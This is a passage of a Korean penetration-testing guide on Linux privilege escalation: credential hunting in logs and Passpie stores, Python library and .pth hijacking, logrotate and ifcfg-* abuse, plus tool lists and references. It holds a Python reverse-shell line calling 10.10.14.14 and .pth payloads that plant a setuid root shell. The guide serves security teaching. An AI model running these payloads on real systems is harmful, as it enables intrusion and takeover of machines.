[Passpie의 기본 데이터베이스](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database)는 `~/.passpie/`이며, 그룹 디렉터리에 `.keys` 키링과 암호화된 `.pass` 자격 증명 파일이 있습니다. 데이터베이스 디렉터리가 보인다는 것은 경로를 찾았다는 의미일 뿐입니다. 키와 관련 암호화 항목에 접근할 수 있는지, 마스터 암호가 필요한지, 복구한 자격 증명이 더 높은 권한을 가진 계정의 것인지 확인하세요. Passpie는 [사용자 지정 데이터베이스 경로](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases)도 지원하므로 기본 경로만으로 모든 위치를 파악할 수는 없습니다. 자동 열거에서는 자격 증명을 내보내거나 키 자료를 출력하지 않고 메타데이터만 나열해야 합니다.

### <span class="translation-source-anchor" id="logs"></span>로그

로그를 읽을 수 있다면 로그에서 **흥미롭거나 기밀인 정보**를 찾을 수 있습니다. 로그가 더 이상할수록 더 흥미로울 것입니다(아마도).\
또한 잘못 구성된(백도어가 심어진?) 일부 "**불량**" **감사 로그**는 이 게시물에서 설명한 것처럼 감사 로그에 **비밀번호를 기록**할 수 있습니다: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

로그를 **읽으려면** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) 그룹이 큰 도움이 됩니다.

### <span class="translation-source-anchor" id="shell-files"></span>셸 파일

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>일반 자격 증명 검색/정규식

파일 **이름**이나 **내용**에 "**password**"라는 단어가 포함된 파일을 찾고, 로그에서 IP 주소와 이메일, 해시 정규식도 확인하세요.\
이 모든 작업을 수행하는 방법을 여기서 일일이 나열하지는 않겠지만, 관심이 있다면 [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh)가 수행하는 마지막 검사 항목을 확인해 보세요.

## <span class="translation-source-anchor" id="writable-files"></span>쓰기 가능한 파일

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Python 라이브러리 하이재킹

Python 스크립트가 **어디에서** 실행될지 알고 있고 해당 폴더에 **쓸 수 있거나** **Python 라이브러리를 수정할 수 있다면**, OS 라이브러리를 수정해 백도어를 심을 수 있습니다(Python 스크립트가 실행될 위치에 쓸 수 있다면 os.py 라이브러리를 복사해 붙여 넣으세요).

**라이브러리에 백도어를 심으려면** os.py 라이브러리 끝에 다음 줄을 추가하면 됩니다(IP와 PORT를 변경하세요).

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>`site.addsitedir()`에서 처리되는 쓰기 가능한 `.pth` 파일

`site.addsitedir(DIR)`를 `sys.path.append(DIR)`와 동일한 것으로 취급하지 마세요. 이 함수는 `DIR`에 있는 모든 `*.pth` 파일도 처리합니다. `import` 뒤에 공백이나 탭이 오는 줄은 Python 코드로 실행됩니다. 경로가 적힌 줄은 대신 사이트 디렉터리를 기준으로 해석되며, 해당 경로가 존재할 때만 추가됩니다.<sup>[[38]](#references)</sup>

sudo 실행이 허용된 Python 프로그램이나 그 밖의 권한이 높은 Python 프로그램이 현재 사용자 또는 사용자가 속한 그룹이 쓰기 가능한 디렉터리에 `site.addsitedir()`를 호출하면 권한 상승으로 이어질 수 있습니다. 권한이 높은 프로그램이 가져오기 경로를 설정하는 동안, 정상 작업을 실행하기 전에 `.pth` 코드가 실행됩니다.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

실행 가능한 `.pth` 내용은 한 줄이어야 하지만, 세미콜론을 사용하면 여러 문장을 넣을 수 있습니다. 예를 들어 root 권한으로 실행되는 경로에서 setuid가 설정된 Bash 복사본을 만들 수 있으며, 유효 ID를 유지하려면 Bash를 `-p` 옵션과 함께 실행하세요.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

`-S` 옵션은 Python의 자동 `site` 초기화만 비활성화합니다. 프로그램이 `site`를 명시적으로 가져와 `site.addsitedir()`를 호출하는 경우에는 보호하지 않습니다. 공격자가 쓸 수 있는 디렉터리를 권한이 높은 프로세스의 가져오기 경로에서 제거하고, 디렉터리와 그 안의 `.pth` 파일은 권한이 높은 관리자만 소유하고 쓸 수 있도록 하세요.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>logrotate 악용

권한이 높은 `logrotate` 작업이 실제로 로그를 회전하는 동안 낮은 권한의 사용자가 교체하거나 다른 곳으로 연결할 수 있는 디렉터리 아래의 로그를 처리하면, 사용자 간 파일 쓰기 경로가 생길 수 있습니다. 로그를 쓸 수 있다는 사실만으로는 단서일 뿐입니다. 실제 적용 중인 규칙과 `create`, `olddir`, `su` 지시문, 스케줄러의 유효 ID, 로그 상위 디렉터리에 대한 쓰기 및 검색 권한, 설치된 빌드와 정책이 대상 경로 변경을 허용하는지 확인하세요. 시작 파일에 쓴 내용이 명령 실행으로 이어지려면, 이후 권한이 높은 셸이 해당 파일도 불러와야 합니다. 회전을 유발하거나 경쟁 조건을 시도하지 말고 스케줄, 규칙, 버전 및 패키징, 경로 메타데이터를 확인하세요.

> [!TIP]
> 버전 문자열만으로 `3.18.0` 또는 다른 버전을 악용 가능성의 기준으로 삼지 마세요. [업스트림 변경 기록](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md)에는 여러 릴리스에서 디렉터리 및 심볼릭 링크 보안이 강화된 내용이 기록되어 있으며, 배포판에서 수정 사항을 백포트했을 수도 있습니다. [업스트림 설명서](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in)는 권한이 없는 사용자가 관리하는 디렉터리의 로그를 root가 회전하는 경우 `su`를 사용할 것을 권장합니다. 실제 적용 중인 규칙과 동작을 확인하세요.

이 취약점에 대한 자세한 정보는 다음 페이지에서 확인할 수 있습니다. [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

이 취약점은 [**logrotten**](https://github.com/whotwagner/logrotten)으로 악용할 수 있습니다.

이 취약점은 [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx 로그)** 와 매우 유사합니다. 따라서 로그를 변경할 수 있는 경우, 해당 로그를 관리하는 주체를 확인하고 로그를 심볼릭 링크로 대체해 권한을 상승시킬 수 있는지 확인하세요.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**취약점 참고 자료:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

하위 권한 사용자가 `ifcfg-*` 파일을 만들거나 변경할 수 **있고** , 권한이 있는 네트워크 활성화 경로에서 바로 그 파일을 읽는다면 검토 대상으로 삼을 만합니다. 실제 파일 및 디렉터리 권한, 선택된 인터페이스, 설치된 `ifup`/`ifdown` 구현, 그리고 이를 호출하는 주체를 확인하세요. 파일을 쓸 수 있다는 사실만으로 코드가 실행되지는 않습니다. [Red Hat의 RHEL 7 네트워킹 가이드](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files)는 레거시 네트워크 스크립트와 NetworkManager를 구분합니다: 후자는 그 자체로 전자를 실행하지 않습니다. [RHEL 8 문서](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking)에는 기본 `ifup`/`ifdown`은 NetworkManager를 사용하고, 선택 사항인 레거시 패키지는 셸 스크립트를 제공한다고 나와 있습니다.

실제로 권한이 있는 레거시 스크립트를 사용하는 시스템에서는 따옴표로 감싸지지 않고 셸에서 읽히는 `ifcfg-*` 할당문(예: `NAME=`)이 코드 실행 경계를 넘을 수 있습니다. 정확한 파서, 값, 활성화 경로를 확인하세요. 파일 이름이나 NetworkManager가 설치되어 있다는 사실만으로 셸에서 해석된다고 단정하지 마세요. sudo로 실행이 허용된 래퍼가 호출자 입력을 `ifcfg-*` 파일에 쓰고 레거시 `ifup`을 호출한다면, 호출자가 파일을 직접 편집할 수 없는 경우에도 이 경계를 넘는 별도의 경로가 됩니다.

예: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Network와 /bin/id 사이의 공백에 유의하세요_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd 및 rc.d**

`/etc/init.d` 디렉터리에는 **클래식 Linux 서비스 관리 시스템**인 System V init(SysVinit)의 **스크립트**가 있습니다. 여기에는 서비스를 `start`, `stop`, `restart`하고 때로는 `reload` 스크립트가 포함됩니다. 이 스크립트는 직접 실행하거나 `/etc/rc?.d/`에 있는 심볼릭 링크를 통해 실행할 수 있습니다. Red Hat 시스템에서 사용할 수 있는 또 다른 경로는 `/etc/rc.d/init.d`입니다.

반면 `/etc/init`은 Ubuntu가 도입한 새로운 **서비스 관리** 시스템인 **Upstart**와 관련이 있으며, 서비스 관리 작업에 구성 파일을 사용합니다. Upstart로 전환된 뒤에도 Upstart의 호환성 계층 덕분에 SysVinit 스크립트는 Upstart 구성과 함께 계속 사용됩니다.

**systemd**는 현대적인 초기화 및 서비스 관리자로 등장했으며, 필요에 따른 데몬 시작, 자동 마운트 관리, 시스템 상태 스냅샷 등의 고급 기능을 제공합니다. 배포판 패키지용 파일은 `/usr/lib/systemd/`에, 관리자가 수정하는 파일은 `/etc/systemd/system/`에 구성해 시스템 관리 절차를 간소화합니다.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>기타 기법

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>NFS 권한 상승


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>제한된 셸에서 벗어나기


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Android 루팅 프레임워크: 관리자 채널 악용

Android 루팅 프레임워크는 일반적으로 시스템 호출을 후킹해 사용자 공간 관리자에 권한 있는 커널 기능을 노출합니다. 관리자 인증이 취약하면(예: 파일 디스크립터 순서에 기반한 서명 검사 또는 취약한 비밀번호 체계) 로컬 앱이 관리자를 사칭해 이미 루팅된 기기에서 루트 권한을 획득할 수 있습니다. 자세한 내용과 악용 방법은 여기에서 확인하세요:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>정규식 기반 exec를 통한 VMware Tools 서비스 검색 LPE (CWE-426) (CVE-2025-41244)

VMware Tools/Aria Operations의 정규식 기반 서비스 검색은 프로세스 명령줄에서 바이너리 경로를 추출해 권한이 높은 컨텍스트에서 -v 옵션과 함께 실행할 수 있습니다. 지나치게 허용적인 패턴(예: \S)은 쓰기 가능한 위치(예: /tmp/httpd)에 공격자가 배치한 리스너와 일치할 수 있으며, 이로 인해 root 권한으로 코드가 실행될 수 있습니다(CWE-426 신뢰할 수 없는 검색 경로).<sup>[[27]](#references)</sup>

자세한 내용과 다른 검색/모니터링 스택에도 적용할 수 있는 일반화된 패턴은 여기에서 확인하세요:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>커널 보안 보호 기능

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>추가 도움말

[정적 Impacket 바이너리](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Linux/Unix 권한 상승 도구

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Linux 로컬 권한 상승 벡터를 찾는 데 가장 좋은 도구:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(-t 옵션)\
**열거**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**유닉스 권한 상승 점검:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux 권한 검사기:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Linux 및 MAC의 커널 취약점 열거 [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**메타스플로잇:** _**multi/recon/local_exploit_suggester**_\
**리눅스 익스플로잇 제안 도구:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (물리적 접근):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**추가 스크립트 모음**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [0xdf – HTB Planning (Crontab UI 권한 상승, zip -P 자격 증명 재사용)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: cron에서 실행되는 모니터용 위조된 .text_sig 페이로드](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: Neighborhood Watch 우회 (sudo env_keep PATH 하이재킹)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [기본 Linux 권한 상승](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Linux 권한 상승 가이드](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [공격과 방어: 2016년 Linux 권한 상승 기법](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [아무도 명령 실행을 예상하지 못한다!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Linux 권한 상승)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – 실습 문제 풀이 - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Linux 권한 상승을 위한 팁과 요령](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Linux 열거 및 권한 상승 도구](https://github.com/rtcrowley/linux-private-i)
- [14] [소켓이란?](https://www.linux.com/news/what-socket/)
- [15] [Peppo (Proving Grounds) 풀이](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [D-BUS에 접속하기](https://www.linuxjournal.com/article/7744)
- [17] [SUID 실행 파일을 이용한 Linux 권한 상승](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo 2부 – Linux 권한 상승](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Linux에서 ACL 관리하기](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [network-scripts를 통한 Redhat/CentOS 루트 권한 획득](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [systemd란?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (로그를 통한 Bash 산술식 인젝션, 전체 공격 체인)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [GNU Bash 매뉴얼 – BASH_ENV (비대화형 시작 파일)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB 환경 (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + TF_VAR 심볼릭 링크를 이용한 권한 상승)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (pg_basebackup 크론 복사 → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – 이름을 말해 보세요, VMware가 권한을 높여드립니다 (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Sudo chroot 권한 상승](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – CVE-2025-32462 및 CVE-2025-32463 Sudo 권한 상승 취약점](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: 둘러봄](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – PYC 저장소 디렉터리](https://peps.python.org/pep-3147/)
- [32] [Python importlib 문서](https://docs.python.org/3/library/importlib.html)
- [33] [polkit/polkit 이슈 #74](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [@paragonsec의 트윗](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Linux에서 암호 기록하기](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - logrotate 경쟁 조건의 세부 정보](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Python 3.10 문서 – `site` 및 경로 구성 파일](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
